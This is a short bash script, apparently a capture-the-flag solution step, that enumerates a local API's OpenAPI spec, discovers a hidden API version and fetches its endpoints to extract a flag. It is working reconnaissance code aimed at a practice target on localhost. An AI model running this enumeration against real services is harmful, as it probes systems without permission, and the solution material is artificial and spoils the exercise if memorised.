#!/usr/bin/env bash
# 05 API discovery from a Kali terminal: spec with curl | jq, version hint, walk the hidden version's endpoints.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
curl -s $T/openapi.json | jq -r '.paths | keys[]'
curl -s $T/api/v1/status | jq -c .
for v in $(curl -s $T/api/v1/status | jq -r '.supported_versions[]'); do
  for ep in $(curl -s "$T/api/$v/" | jq -r '.endpoints[]?' 2>/dev/null); do
    echo "[*] $ep"; curl -s "$T$ep" >> /tmp/wk/w05
  done
done
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w05 | head -1)"; rm -f /tmp/wk/w05
